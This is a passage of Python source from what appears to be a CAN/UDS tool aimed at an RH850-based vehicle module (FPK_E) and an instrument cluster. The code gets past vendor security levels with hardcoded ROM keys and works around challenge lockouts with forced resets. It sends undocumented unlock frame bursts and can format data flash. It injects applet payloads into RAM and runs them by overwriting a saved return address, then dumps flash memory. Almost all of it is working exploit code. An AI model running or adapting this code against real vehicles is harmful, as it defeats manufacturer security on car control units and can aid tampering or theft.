        # Stage A: `2E FD30 42` ('B') formats all EEL VBs cleanly via non-blocking `R_EEL_CMD_FORMAT`
        # without arming premature `FUN_ram_000a4e8a(5, 0)` halt/reset.
        fmt42_ok = False
        reporter.can_log(f"FD11 SL7 running FD30 42 (R_EEL_CMD_FORMAT non-reset, attempt #{_fmt_att + 1}/2)")
        try:
            link.request_uds(did_format_no_reset_cmd, 0x6E, timeout=35.0, allow_pending=True, max_pending=35.0)
            fmt42_ok = True
            formatted = True
        except UdsNegativeResponse as exc_f42_nrc:
            reporter.can_log(f"FD11 SL7 FD30 42: {exc_f42_nrc}")
            if exc_f42_nrc.nrc in (0x31, 0x33) and not _reauth_sl7():
                continue
        except Exception as exc_f42:
            reporter.can_log(f"FD11 SL7 FD30 42: {exc_f42}")
            if _is_uds_pending_hang(exc_f42):
                _wait_reboot_and_wake()
                if _probe_ram_write():
                    return True, cur_key, cur_ident, True, True
                if ev_fee_timeout is not None and _sync_boot_boundary(max_wait=1.75):
                    cycling_detected = True
                continue

        if not _reauth_sl7():
            continue
        # Stage B: `2E FD30 00` arms immediate hardware `SWRESA` reset (`FUN_ram_000a4e8a(5, 0)`) right after
        # `6E FD30` TX confirmation without hanging inside `11 02`'s `NvM_WriteAll` on a passive EEL pool.
        reporter.can_log(
            f"FD11 SL7 running FD30 00 ({'SWRESA reset after FD30 42' if fmt42_ok else 'R_EEL_CMD_FORMAT + reset'}, attempt #{_fmt_att + 1}/2)"
        )
        try:
            link.request_uds(did_format_reset_cmd, 0x6E, timeout=35.0, allow_pending=True, max_pending=35.0)
            formatted = True
            break
        except Exception as exc_f00:
            reporter.can_log(f"FD11 SL7 FD30 00: {exc_f00}")
            if fmt42_ok or _is_uds_pending_hang(exc_f00):
                _wait_reboot_and_wake()
                if _probe_ram_write():
                    return True, cur_key, cur_ident, True, True
                formatted = True
                if fmt42_ok:
                    break

    if formatted:
        _wait_reboot_and_wake()
        if _probe_ram_write():
            return True, cur_key, cur_ident, True, True
        with contextlib.suppress(Exception):
            link.request_uds(did_reset_cmd, 0x51, timeout=2.5)
        _wait_reboot_and_wake()
        if _probe_ram_write():
            return True, cur_key, cur_ident, True, True

    return False, cur_key, cur_ident, False, formatted


def fpke_try_fd11_recovery(
    link: FpkeCanLink,
    *,
    fd11_bundle: dict[str, Any] | None = None,
    needs_write: bool = True,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any] | None:
    """Fallback UDS `10 60 -> 2E FD11` recovery (`Supplier Level 7`) when `Level 8` stream initialization is unavailable."""
    from contitool.core.kombi import KOMBI_VIRGIN_ROM_FD11_ID, KOMBI_VIRGIN_ROM_SL6_KEY, KOMBI_VIRGIN_ROM_SL7_KEY

    t16 = bytes(range(16))
    t8 = bytes(range(0x10, 0x18))
    saved_entries = _find_saved_fpke_fd11_keys(link)
    cand_fid = str((fd11_bundle or {}).get("fd11_id") or "").strip().lower()
    cand_l7 = (fd11_bundle or {}).get("l7")
    cand_l6 = (fd11_bundle or {}).get("l6")

    levels_to_try = (7,) if (needs_write and bool((fd11_bundle or {}).get("allow_eel_unlock"))) else (7, 6)
    link._fpke_fd11_bundle = dict(fd11_bundle or {})
    reporter.info(tr("can.fpke.level8_unavailable_trying_fd11_lv7_recovery"))
    raw_bus = getattr(getattr(link, "bus", None), "_bus", None) or getattr(link, "bus", None)
    raw_mod = str(getattr(getattr(raw_bus, "__class__", None), "__module__", "") or "")
    is_test_bus = raw_mod.startswith(("test", "unittest"))
    link.start_keepalive()
    if getattr(link, "_eel_nvm_busy", False):
        _wait_fpke_dcm_idle(link, max_wait=0.1 if is_test_bus else 6.0, reporter=reporter)

    def _reset_fd11_ram_lockout_once() -> bool:
        if getattr(link, "_fd11_lockout_reset_tried", False):
            return False
        link._fd11_lockout_reset_tried = True
        reporter.can_log("FD11 RAM challenge lockout detected — sending UDS 11 02 reset to clear counter")
        try:
            link.start_keepalive()
            link.request_uds(b"\x11\x02", 0x51, timeout=2.5)
            wait_end = time.monotonic() + (0.05 if is_test_bus else 4.0)
            while time.monotonic() < wait_end:
                with contextlib.suppress(Exception):
                    link.bus.recv(timeout=min(0.05, max(0.005, wait_end - time.monotonic())))
            wake_dl = time.monotonic() + (0.2 if is_test_bus else 4.5)
            while time.monotonic() < wake_dl:
                try:
                    link.request_uds(b"\x10\x03", 0x50, timeout=0.8, allow_pending=False)
                    break
                except Exception:
                    time.sleep(0.02 if is_test_bus else 0.25)
            link.request_uds(b"\x10\x60", 0x50, timeout=2.5)
            return True
        except Exception as exc_rst:
            reporter.can_log(f"FD11 lockout UDS 11 02 reset failed: {exc_rst}")
            return False

    def _sync_cold_boot_once(max_wait: float = 1.65) -> bool:
        if is_test_bus or link._needs_hw_uds():
            return False
        dl = time.monotonic() + max_wait
        while time.monotonic() < dl:
            rem = max(0.005, min(0.05, dl - time.monotonic()))
            msg = None
            with contextlib.suppress(Exception):
                msg = link.bus.recv(timeout=rem)
            if msg is None:
                continue
            arb = int(getattr(msg, "arbitration_id", -1))
            is_ext = bool(getattr(msg, "is_extended_id", False))
            raw = bytes(getattr(msg, "data", b"") or b"")
            link.rx_frames += 1
            link._record_frame("rx", arb, is_ext, raw)
            if is_ext and arb == 0x1B000014 and len(raw) >= 4 and raw[0] == 0x14 and (raw[2] & 0x40) == 0:
                return True
        return False

    for req_level in levels_to_try:
        try:
            _sync_cold_boot_once(max_wait=1.65)
            with contextlib.suppress(Exception):
                link.request_uds(b"\x10\x03", 0x50, timeout=0.6)
            link.request_uds(b"\x10\x60", 0x50, timeout=1.5)
            req03 = b"\x2e\xfd\x11\x03" + t16 + t8 + bytes([req_level])
            try:
                ch = link.request_uds(req03, 0x6E, timeout=2.0)
            except UdsNegativeResponse as exc03:
                if exc03.sid == 0x2E and exc03.nrc in (0x21, 0x22, 0x24, 0x33):
                    with contextlib.suppress(Exception):
                        link.request_uds(b"\x2e\xfd\x11\x04" + bytes(32), 0x6E, timeout=1.2)
                        link.request_uds(b"\x10\x01", 0x50, timeout=0.8)
                        link.request_uds(b"\x10\x03", 0x50, timeout=1.5)
                        link.request_uds(b"\x10\x60", 0x50, timeout=2.5)
                    try:
                        ch = link.request_uds(req03, 0x6E, timeout=2.5)
                    except UdsNegativeResponse as exc03_retry:
                        if exc03_retry.sid == 0x2E and exc03_retry.nrc == 0x33 and _reset_fd11_ram_lockout_once():
                            ch = link.request_uds(req03, 0x6E, timeout=2.5)
                        else:
                            raise
                else:
                    reporter.can_log(f"FD11 SL{req_level} challenge rejected: {exc03}")
                    continue
        except Exception as exc_open:
            reporter.can_log(f"FD11 SL{req_level} session open failed: {exc_open}")
            continue
        if len(ch) != 26 or ch[:3] != b"\x6e\xfd\x11":
            continue
        ch_8b = bytes(ch[3:11])
        id_15b = bytes(ch[11:26])
        if ch_8b in (b"\xff" * 8, b"\x00" * 8):
            # RAM FD11 challenge counter lockout ([0xFEDF5A1E] > 2) from a previous run: clear via UDS 11 02 reset once
            if _reset_fd11_ram_lockout_once():
                with contextlib.suppress(Exception):
                    ch = link.request_uds(req03, 0x6E, timeout=2.5)
                    if len(ch) == 26 and ch[:3] == b"\x6e\xfd\x11":
                        ch_8b = bytes(ch[3:11])
                        id_15b = bytes(ch[11:26])
            if ch_8b in (b"\xff" * 8, b"\x00" * 8):
                continue
        live_fid = id_15b.hex().lower()
        reporter.can_log(f"FD11 SL{req_level} challenge OK (live ID={live_fid.upper()})")

        ordered_keys: list[bytes] = []

        def _add_key(k: Any) -> None:
            if isinstance(k, bytes) and len(k) == 16 and k not in ordered_keys:
                ordered_keys.append(k)

        cand_lvl_key = cand_l7 if req_level == 7 else cand_l6
        fpke_rom_key = FPKE_VIRGIN_ROM_SL7_KEY if req_level == 7 else FPKE_VIRGIN_ROM_SL6_KEY
        kombi_rom_key = KOMBI_VIRGIN_ROM_SL7_KEY if req_level == 7 else KOMBI_VIRGIN_ROM_SL6_KEY
        if id_15b == FPKE_VIRGIN_ROM_FD11_ID:
            _add_key(fpke_rom_key)
        elif id_15b == KOMBI_VIRGIN_ROM_FD11_ID:
            _add_key(kombi_rom_key)
        else:
            if cand_fid and live_fid == cand_fid:
                _add_key(cand_lvl_key)
            for s_fid, s_lvl, s_key in saved_entries:
                if s_lvl == req_level and s_fid and s_fid == live_fid:
                    _add_key(s_key)
            if id_15b == b"\xff" * 15:
                _add_key(b"\xff" * 16)
            elif id_15b == b"\x00" * 15:
                _add_key(b"\x00" * 16)
            _add_key(cand_lvl_key)
            for _s_fid, s_lvl, s_key in saved_entries:
                if s_lvl == req_level and len(ordered_keys) < 2:
                    _add_key(s_key)
            _add_key(b"\xff" * 16)
            _add_key(fpke_rom_key)
        # Never send >2 FD11 03 challenges per boot ([0xFEDF5A1E] > 2 triggers RAM lockout)
        ordered_keys = ordered_keys[:2]

        for idx_k, key_16b in enumerate(ordered_keys):
            cur_ch: bytes | None = ch if idx_k == 0 else None
            try:
                ident_hex = _fpke_auth_fd11_level(link, key_16b, level=req_level, challenge=cur_ch)
            except Exception as auth_exc:
                reporter.can_log(f"FD11 SL{req_level} key #{idx_k + 1}/{len(ordered_keys)} rejected: {auth_exc}")
                continue
            link._fpke_fd11_recovery = (req_level, key_16b)

            try:
                cflash_16 = fpke_read_memory_0x23(link, FPKE_CFLASH_ADDR, 16, timeout=2.0)
                if cflash_16[:4] != FPKE_CFLASH_CONTROL_PREFIX:
                    break
            except Exception as rd_exc:
                reporter.can_log(f"FD11 SL{req_level} UDS 0x23 verify failed: {rd_exc}")
                break

            prof = _resolve_link_profile(link)
            can_write_0x3d = False
            src_param = int(prof["source_param"])
            try:
                orig_p = fpke_read_memory_0x23(link, src_param, 4, timeout=1.5)
                link.request_uds(
                    b"\x3d\x44" + src_param.to_bytes(4, "big") + b"\x00\x00\x00\x04" + orig_p,
                    0x7D,
                    timeout=2.0,
                )
                can_write_0x3d = True
            except Exception as wr_exc:
                can_write_0x3d = False
                reporter.can_log(f"FD11 SL{req_level} UDS 0x3D RAM probe failed: {wr_exc}")

            if can_write_0x3d or not needs_write:
                prof = _refine_link_profile_from_stack(link, force=True)
                src_param = int(prof["source_param"])

            if (
                not can_write_0x3d
                and needs_write
                and link.gateway_burst is None
                and not getattr(link, "_ec_arm_silent", False)
                and not getattr(link, "_eel_nvm_busy", False)
            ):
                with contextlib.suppress(Exception):
                    link.request_uds(bytes.fromhex("2e051401"), 0x6E, timeout=2.0, max_pending=2.5)
                    link.drain_rx(quick=True)
                    for arm_i, arm_p in enumerate(FPKE_ARM_FRAMES):
                        link.send_frame(FPKE_ARM_ID, arm_p, extended=True)
                        if arm_i + 1 < len(FPKE_ARM_FRAMES):
                            time.sleep(0.1)
                    msg_ee = link.receive_frame(FPKE_ARM_RESPONSE_ID, extended=True, timeout=1.2)
                    if bytes(msg_ee.data)[:2] == b"\x14\x02":
                        burst = fpke_level8_frames(str(prof["name"]))
                        with link.paused_keepalive():
                            for arb_b, raw_b in burst:
                                link.send_frame(arb_b, raw_b, extended=True)
                                if frame_delay > 0:
                                    time.sleep(frame_delay)
                        time.sleep(0.5)
                        fpke_verify_level8_control(link)
                        orig_p2 = fpke_read_memory_0x23(link, src_param, 4, timeout=1.5)
                        fpke_write_memory_0x3d(link, src_param, orig_p2, timeout=2.0)
                        can_write_0x3d = True

            fde3_unlocked = False
            eel_formatted = False
            if (
                req_level == 7
                and needs_write
                and not can_write_0x3d
                and bool((fd11_bundle or {}).get("allow_eel_unlock"))
            ):
                can_write_0x3d, key_16b, ident_hex, fde3_unlocked, eel_formatted = _fpke_fd11_prepare_eel_restore(
                    link,
                    working_key=key_16b,
                    ident_hex=ident_hex,
                    fd11_bundle=fd11_bundle or {},
                    is_test_bus=is_test_bus,
                    reporter=reporter,
                )
                prof = _resolve_link_profile(link)

            if needs_write and not can_write_0x3d:
                break

            if can_write_0x3d:
                with contextlib.suppress(Exception):
                    fpke_write_memory_0x3d(link, int(prof["level_address"]), b"\x08", timeout=1.5)
                    link._fpke_fd11_elevated_l8 = True

            link.level8_active = True
            link._fpke_fd11_recovery = (req_level, key_16b)
            reporter.can_log(
                f"FD11 SL{req_level} recovery ready: profile={prof['name']} "
                f"write_0x3d={can_write_0x3d} fde3={fde3_unlocked} formatted={eel_formatted}"
            )
            reporter.info(
                tr(
                    "can.fpke.fd11_lv7_recovery_established",
                    level=req_level,
                    identifier=ident_hex.upper(),
                )
            )
            return {
                "sw_profile": prof["name"],
                "method": f"fd11_sl{req_level}_recovery",
                "vendor_level": req_level,
                "fd11_identifier": ident_hex,
                "can_write_0x3d": can_write_0x3d,
                "fde3_unlocked": fde3_unlocked,
                "eel_formatted": eel_formatted,
                "cflash_first_16": cflash_16.hex(),
            }
    return None


def fpke_authenticate_fd11(
    link: FpkeCanLink,
    key_16b: bytes,
    *,
    expected_id_hex: str | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> str:
    """Authenticate vendor level 6 via standard `2E FD11 03 / 04 / 06` using a known 16-byte AES-128 key."""
    if len(key_16b) != 16:
        raise ValueError("FD11 key must contain exactly 16 bytes")
    t16 = bytes(range(16))
    t8 = bytes(range(0x10, 0x18))
    link.request_uds(b"\x10\x60", 0x50, timeout=4.0)
    challenge = link.request_uds(b"\x2e\xfd\x11\x03" + t16 + t8 + b"\x06", 0x6E, timeout=4.0)
    if len(challenge) != 26 or challenge[:3] != b"\x6e\xfd\x11":
        raise RuntimeError(f"Unexpected FD11 challenge response: {challenge.hex()}")
    identifier = challenge[11:26].hex()
    if expected_id_hex is not None and identifier.lower() != expected_id_hex.lower():
        raise RuntimeError(f"FD11 challenge identifier mismatch: {identifier} != {expected_id_hex}")
    proof = build_fd11_proof(challenge, key_16b, t16=t16, t8=t8)
    resp04 = link.request_uds(b"\x2e\xfd\x11\x04" + proof, 0x6E, timeout=4.0)
    if resp04 != b"\x6e\xfd\x11":
        raise RuntimeError(f"FD11 04 rejected: {resp04.hex()}")
    resp06 = link.request_uds(b"\x2e\xfd\x11\x06", 0x6E, timeout=4.0)
    if len(resp06) == 39 and resp06[:3] == b"\x6e\xfd\x11":
        crc_calc = struct.pack("<I", zlib.crc32(resp06[3:-4]) & 0xFFFFFFFF)
        if crc_calc != resp06[-4:]:
            raise RuntimeError("FD11 06 response CRC-32 mismatch")
    elif resp06 != b"\x6e\xfd\x11":
        raise RuntimeError(f"FD11 06 rejected: {resp06.hex()}")
    reporter.success(tr("can.fpke.standard_fd11_authentication_vendor_level_6"))
    return identifier


# ────────────────────────────── Memory Readers (Fast Stream + UDS 0x23 / Applet Fallback) ──────────────────────────────


@contextlib.contextmanager
def _applet_ram_guard(
    link: FpkeCanLink,
    payload: bytes,
    *,
    param_size: int = 4,
    save_result: bool = True,
    check_bfaselr: bool = False,
    payload_factory: Callable[[dict[str, Any]], bytes] | None = None,
) -> Iterator[dict[str, Any]]:
    """Save SX RAM (`applet_entry`, `source_param`, `result_addr`), upload `payload`, and guarantee RAM restoration."""
    prof = _resolve_link_profile(link)
    orig_prof_name = str(prof["name"])
    app_entry = int(prof["applet_entry"])
    src_param = int(prof["source_param"])
    res_addr = int(prof["result_addr"])
    mark_addr = int(prof["marker_addr"])
    saved_ret_addr = int(prof["saved_return"])
    exp_caller_ret = int(prof["caller_return"]).to_bytes(4, "little")

    saved_return = fpke_read_memory_0x23(link, saved_ret_addr, 4)
    if saved_return != exp_caller_ret:
        prof = _refine_link_profile_from_stack(link, force=True)
        saved_ret_addr = int(prof["saved_return"])
        exp_caller_ret = int(prof["caller_return"]).to_bytes(4, "little")
        saved_return = fpke_read_memory_0x23(link, saved_ret_addr, 4)
    if saved_return != exp_caller_ret and _scan_live_saved_return(link, prof) is not None:
        prof = _resolve_link_profile(link)
        saved_ret_addr = int(prof["saved_return"])
        saved_return = exp_caller_ret
    if saved_return != exp_caller_ret:
        raise RuntimeError(
            f"Unexpected saved return at 0x{saved_ret_addr:08X}: {saved_return.hex()} "
            f"(expected {exp_caller_ret.hex()})"
        )
    if str(prof["name"]) != orig_prof_name:
        if payload_factory is None:
            raise RuntimeError(
                f"Applet payload was built for profile {orig_prof_name}, but live stack matched {prof['name']}"
            )
        payload = payload_factory(prof)
        app_entry = int(prof["applet_entry"])
        src_param = int(prof["source_param"])
        res_addr = int(prof["result_addr"])
        mark_addr = int(prof["marker_addr"])

    orig_entry = fpke_read_memory_0x23(link, app_entry, len(payload))
    orig_param = fpke_read_memory_0x23(link, src_param, param_size)
    orig_result = (
        fpke_read_memory_0x23(link, res_addr, FPKE_RESULT_SIZE)
        if save_result
        else fpke_read_memory_0x23(link, mark_addr, 32)
    )
    if check_bfaselr:
        init_bfaselr = fpke_read_memory_0x23(link, BFASELR_ADDR, 1)
        if init_bfaselr != b"\x00":
            raise RuntimeError(f"Unexpected initial BFASELR: {init_bfaselr.hex()}")

    fpke_write_memory_0x3d(link, app_entry, payload)
    prev_applet = getattr(link, "_active_applet_image", None)
    link._active_applet_image = (app_entry, payload)
    state: dict[str, Any] = {"ram_restored": False, "payload": payload}
    try:
        yield state
    finally:
        link._active_applet_image = prev_applet
        for _rst_try in range(2):
            try:
                fpke_write_memory_0x3d(link, app_entry, orig_entry)
                fpke_write_memory_0x3d(link, src_param, orig_param)
                if save_result:
                    fpke_write_memory_0x3d(link, res_addr, orig_result)
                else:
                    fpke_write_memory_0x3d(link, mark_addr, orig_result)
                restored = (
                    fpke_read_memory_0x23(link, app_entry, len(payload)) == orig_entry
                    and fpke_read_memory_0x23(link, src_param, param_size) == orig_param
                    and (
                        fpke_read_memory_0x23(link, res_addr, FPKE_RESULT_SIZE) == orig_result
                        if save_result
                        else fpke_read_memory_0x23(link, mark_addr, 32) == orig_result
                    )
                    and (not check_bfaselr or fpke_read_memory_0x23(link, BFASELR_ADDR, 1) == bytes(1))
                )
                state["ram_restored"] = restored
                if restored:
                    break
            except Exception:
                if _rst_try == 0 and getattr(link, "_fpke_fd11_recovery", None) is not None:
                    with contextlib.suppress(Exception):
                        _reenter_session_1060(link)
                    continue
                break


def _stream_chunk_via_rscan(
    link: FpkeCanLink,
    address: int,
    size: int,
    *,
    frame_timeout: float = 1.2,
    stream_state: dict[str, int] | None = None,
    pause_keepalive: bool = True,
) -> bytes:
    """Trigger the uploaded SX RAM RSCAN0 `TM17` streaming applet for `size` bytes (multiple of 8) and collect `0x6F1` frames."""
    if size <= 0 or size % 8 != 0:
        raise ValueError(f"Stream chunk size must be a positive multiple of 8, got {size}")
    prof = _resolve_link_profile(link)
    app_entry = int(prof["applet_entry"])
    src_param = int(prof["source_param"])
    saved_ret_addr = int(prof["saved_return"])
    frames_needed = size // 8
    addr_u32 = address & 0xFFFFFFFF
    if (
        stream_state is None
        or stream_state.get("next_addr") != addr_u32
        or stream_state.get("frames") != frames_needed
    ):
        fpke_write_memory_0x3d(link, src_param, struct.pack("<II", addr_u32, frames_needed))
    trigger_req = (
        b"\x3d\x44"
        + saved_ret_addr.to_bytes(4, "big")
        + (4).to_bytes(4, "big")
        + app_entry.to_bytes(4, "little")
    )
    collected = bytearray()
    rx_count = 0
    ka_ctx = link.paused_keepalive() if pause_keepalive else contextlib.nullcontext()
    with ka_ctx:
        link.drain_rx(quick=True)
        link.send_uds(trigger_req)
        deadline = time.monotonic() + max(1.5, frames_needed * 0.005 + frame_timeout)
        got_7d = False
        with link.suspend_rx_trace():
            while (len(collected) < size or not got_7d) and time.monotonic() < deadline:
                wait_s = min(frame_timeout, max(0.02, deadline - time.monotonic()))
                msg = link.receive_frame(timeout=wait_s)
                if msg.is_extended_id:
                    continue
                raw = bytes(msg.data)
                if msg.arbitration_id == link.STREAM_RX_ID and len(collected) < size:
                    if len(raw) != 8:
                        raise TimeoutError(
                            f"Short 0x{link.STREAM_RX_ID:03X} frame at 0x{address:08X}: {len(raw)} bytes"
                        )
                    collected.extend(raw)
                    rx_count += 1
                elif msg.arbitration_id == link.UDS_RX_ID and raw:
                    pci_type = raw[0] >> 4
                    if pci_type == 0:
                        sf_len = raw[0] & 0x0F
                        uds_reply = raw[1 : 1 + sf_len]
                        if uds_reply[:1] == b"\x7d":
                            got_7d = True
                            if len(collected) >= size:
                                break
                            deadline = min(deadline, time.monotonic() + 0.08)
                        elif len(uds_reply) >= 3 and uds_reply[0] == 0x7F and uds_reply[2] == 0x78:
                            deadline = max(deadline, time.monotonic() + P2_STAR_WAIT)
                            continue
                        elif uds_reply[:1] == b"\x7f":
                            raise RuntimeError(f"Trigger 0x3D rejected: {uds_reply.hex()}")
                    elif pci_type == 1:
                        # 10-byte positive response `7D 44 <addr:4> <len:4>` arrives as FirstFrame + ConsecutiveFrame
                        link.send_frame(link.UDS_TX_ID, b"\x30\x00\x00", pad=0x55)
                        if raw[2:3] == b"\x7f":
                            raise RuntimeError(f"Trigger 0x3D rejected: {raw.hex()}")
                        deadline = min(deadline, time.monotonic() + 0.25)
                    elif pci_type == 2:
                        got_7d = True
                        if len(collected) >= size:
                            break
                        deadline = min(deadline, time.monotonic() + 0.08)
        link.write_stream_summary(address, size, len(collected), rx_count)
    if len(collected) != size or not got_7d:
        if stream_state is not None:
            stream_state.clear()
        raise TimeoutError(
            f"RSCAN0 stream from 0x{link.STREAM_RX_ID:03X} @ 0x{address:08X} incomplete: "
            f"{len(collected)}/{size} B (got_7d={got_7d})"
        )
    if stream_state is not None:
        stream_state["next_addr"] = (addr_u32 + size) & 0xFFFFFFFF
        stream_state["frames"] = frames_needed
    return bytes(collected)


def fpke_read_region_in_session(
    link: FpkeCanLink,
    *,
    mode: str,
    source: int,
    length: int,
    chunk_size: int = 500,
    use_stream: bool = True,
    label: str = "",
    reporter: OperationReporter = NULL_REPORTER,
) -> tuple[bytes, dict[str, Any]]:
    """Read `[source, source + length)` in an already-authenticated FPK_E session (`direct`, `bflash`, or `uflash`).

    When `use_stream=True` and `length >= 512`, attempts fast RSCAN0 `TM17` (`0x6F1`) streaming first and
    automatically falls back to the hardware-verified UDS `0x23` / `result_addr` buffer method if the adapter drops frames.
    """
    if mode not in ("direct", "bflash", "uflash"):
        raise ValueError(f"Unsupported read mode: {mode}")
    if not (1 <= length <= FPKE_CFLASH_SIZE):
        raise ValueError(f"Read length must be 1..0x{FPKE_CFLASH_SIZE:X}, got {length}")

    reporter.reset_stage_timer()
    reporter.progress(0, length, unit="B", detail=label or mode)
    prof = _refine_link_profile_from_stack(link)
    prof_name = str(prof["name"])

    # 1. Try fast RSCAN0 TM17 streaming for bulk reads (>= 512 B, 8-byte aligned) when requested
    if use_stream and length >= 512 and source % 4 == 0 and length % 8 == 0:
        stream_payload = build_fpke_can_stream_applet(mode, profile=prof_name)
        stream_data = bytearray()
        try:
            with _applet_ram_guard(
                link,
                stream_payload,
                param_size=8,
                save_result=False,
                check_bfaselr=(mode == "bflash"),
                payload_factory=lambda p: build_fpke_can_stream_applet(mode, profile=str(p["name"])),
            ) as guard_state:
                stream_payload = bytes(guard_state.get("payload", stream_payload))
                prof = _resolve_link_profile(link)
                mark_addr = int(prof["marker_addr"])
                offset = 0
                stream_state: dict[str, int] = {}
                was_ka = link.is_keepalive_running()
                with link.paused_keepalive():
                    last_ka = time.monotonic()
                    while offset < length:
                        reporter.check_cancelled()
                        now_t = time.monotonic()
                        if was_ka and now_t - last_ka >= 0.18:
                            with contextlib.suppress(Exception):
                                link.send_kl15_frame(kl15=True)
                                link.send_frame(0x663, b"\x00\x00\x00\x0e\x00\x00\x00\x00", extended=False)
                            last_ka = now_t
                        step = min(FPKE_STREAM_CHUNK_BYTES, length - offset)
                        part = _stream_chunk_via_rscan(
                            link,
                            source + offset,
                            step,
                            stream_state=stream_state,
                            pause_keepalive=False,
                        )
                        stream_data.extend(part)
                        offset += len(part)
                        reporter.progress(offset, length, unit="B", detail=f"{label or mode} @ 0x{source + offset:08X}")
                marker = fpke_read_memory_0x23(link, mark_addr, 4)
                if marker != b"SCAN":
                    raise RuntimeError(f"Stream applet marker mismatch: {marker.hex()}")
            if not guard_state.get("ram_restored"):
                raise RuntimeError("Failed to verify restored applet RAM after streaming")
            out_bytes = bytes(stream_data)
            return out_bytes, {
                "mode": mode,
                "protocol": "rscan_stream_0x6F1",
                "source": f"0x{source:08X}",
                "size": len(out_bytes),
                "chunk_size": FPKE_STREAM_CHUNK_BYTES,
                "requests": (length + FPKE_STREAM_CHUNK_BYTES - 1) // FPKE_STREAM_CHUNK_BYTES,
                "sha256": hashlib.sha256(out_bytes).hexdigest(),
                "payload_sha256": hashlib.sha256(stream_payload).hexdigest(),
                "ram_restored": True,
                "flash_writes": False,
            }
        except (TimeoutError, RuntimeError, UdsNegativeResponse, can.CanError) as exc:
            reporter.warning(
                tr("can.fpke.fast_0x6f1_stream_interrupted_exc_falling_back", exc=exc)
            )
            link.drain_rx(quick=True)
            link.start_keepalive()
            if fpke_check_level8(link) is None:
                link.level8_active = False
                fpke_ensure_level8(link, wake_seconds=1.5, reporter=reporter)
            reporter.reset_stage_timer()

    # 2. Verified UDS 0x23 (`direct`) or 256-byte `result_addr` RAM-buffer applet (`bflash` / `uflash`)
    data = bytearray()
    if mode == "direct":
        raw_bus_r = getattr(getattr(link, "bus", None), "_bus", None) or getattr(link, "bus", None)
        max_direct_chunk = 256 if getattr(raw_bus_r, "serialPortOrig", None) is not None else 500
        eff_chunk = max(1, min(chunk_size, max_direct_chunk))
        chunks = partition_chunks(length, eff_chunk)
        for idx, sz in enumerate(chunks):
            reporter.check_cancelled()
            addr = source + idx * eff_chunk
            data.extend(fpke_read_memory_0x23(link, addr, sz))
            reporter.progress(len(data), length, unit="B", detail=f"{label or 'UDS 0x23'} @ 0x{addr:08X}")
            if idx % 16 == 0 or idx + 1 == len(chunks):
                reporter.can_log(
                    tr(
                        "can.fpke.label_read_data_count_length_bytes",
                        label=label or 'UDS 0x23',
                        data_count=f'{len(data):,}',
                        length=f'{length:,}',
                    )
                )
        out = bytes(data)
        return out, {
            "mode": "direct",
            "protocol": "uds_0x23",
            "source": f"0x{source:08X}",
            "size": len(out),
            "chunk_size": eff_chunk,
            "requests": len(chunks),
            "sha256": hashlib.sha256(out).hexdigest(),
            "ram_restored": None,
            "flash_writes": False,
        }

    # Applet buffer mode (`bflash` or `uflash`) — 256 bytes per call via `result_addr`
    prof = _refine_link_profile_from_stack(link)
    prof_name = str(prof["name"])
    buf_payload = build_fpke_uflash_buf_applet(prof_name) if mode == "uflash" else build_fpke_bflash_buf_applet(prof_name)
    buf_sha = hashlib.sha256(buf_payload).hexdigest()
    with _applet_ram_guard(
        link,
        buf_payload,
        param_size=4,
        save_result=True,
        check_bfaselr=(mode == "bflash"),
        payload_factory=lambda p: (
            build_fpke_uflash_buf_applet(str(p["name"]))
            if mode == "uflash"
            else build_fpke_bflash_buf_applet(str(p["name"]))
        ),
    ) as guard_state:
        buf_sha = hashlib.sha256(bytes(guard_state.get("payload", buf_payload))).hexdigest()
        prof = _resolve_link_profile(link)
        app_entry = int(prof["applet_entry"])
        src_param = int(prof["source_param"])
        res_addr = int(prof["result_addr"])
        saved_ret_addr = int(prof["saved_return"])
        for offset in range(0, length, 256):
            reporter.check_cancelled()
            sz = min(256, length - offset)
            addr = source + offset
            raw = b""
            for _bf_att in range(4):
                try:
                    fpke_write_memory_0x3d(link, src_param, addr.to_bytes(4, "little"))
                    fpke_write_memory_0x3d(link, saved_ret_addr, app_entry.to_bytes(4, "little"))
                    raw = fpke_read_memory_0x23(link, res_addr, FPKE_RESULT_SIZE)
                    if raw[256:260] == b"SCAN":
                        break
                except (TimeoutError, can.CanOperationError, UnexpectedUdsResponse, UdsNegativeResponse):
                    if _bf_att == 3 or getattr(link, "_fpke_fd11_recovery", None) is None:
                        raise
                if _bf_att < 3 and getattr(link, "_fpke_fd11_recovery", None) is not None:
                    with contextlib.suppress(Exception):
                        _reenter_session_1060(link)
            if raw[256:260] != b"SCAN":
                raise RuntimeError(f"Applet SCAN marker mismatch at 0x{addr:08X}: {raw[256:260].hex()}")
            data.extend(raw[:sz])
            reporter.progress(len(data), length, unit="B", detail=f"{label or mode} @ 0x{addr:08X}")
    if not guard_state.get("ram_restored"):
        raise RuntimeError("Failed to restore applet RAM or BFASELR")
    out = bytes(data)
    return out, {
        "mode": mode,
        "protocol": "applet_256b_0x23",
        "source": f"0x{source:08X}",
        "size": len(out),
        "chunk_size": 256,
        "requests": (length + 255) // 256,
        "sha256": hashlib.sha256(out).hexdigest(),
        "payload_sha256": buf_sha,
        "ram_restored": True,
        "flash_writes": False,
    }


# ────────────────────────────── High-Level Workflows ──────────────────────────────


def _read_verified_extra_area(
    link: FpkeCanLink,
    *,
    length: int = FPKE_EXTRA_SIZE,
    label: str = "Extra Area",
    attempts: int = 6,
    retry_delay: float = 0.30,
    reporter: OperationReporter = NULL_REPORTER,
) -> tuple[bytes, dict[str, Any]]:
    """Read RH850 Extra Area (`0xFF300000`) with automatic retry across transient `R_EEL_Handler` DataFlash P/E windows.

    While KL15 keepalive is active, the cluster's background `R_EEL_Handler` / `R_FDL_Handler` task periodically enters
    RV40F DataFlash Program/Erase mode (`FENTRYD = 1`) for ~50–300 ms. During that window `0xFF300000` temporarily
    aliases DataFlash (`0xFF200000` VB 0) instead of Extra Area, failing `validate_fpke_extra_area()`. Passive retry
    lets `R_EEL_Handler` finish cleanly without touching FACI registers.
    """
    last_exc: RuntimeError | None = None
    for attempt in range(1, max(1, attempts) + 1):
        reporter.check_cancelled()
        raw, meta = fpke_read_region_in_session(
            link,
            mode="bflash",
            source=FPKE_EXTRA_ADDR,
            length=length,
            use_stream=False,
            label=label,
            reporter=reporter,
        )
        try:
            if len(raw) >= 0x80:
                validate_fpke_extra_area(raw)
            if attempt > 1:
                meta["eel_contention_retries"] = attempt - 1
            return raw, meta
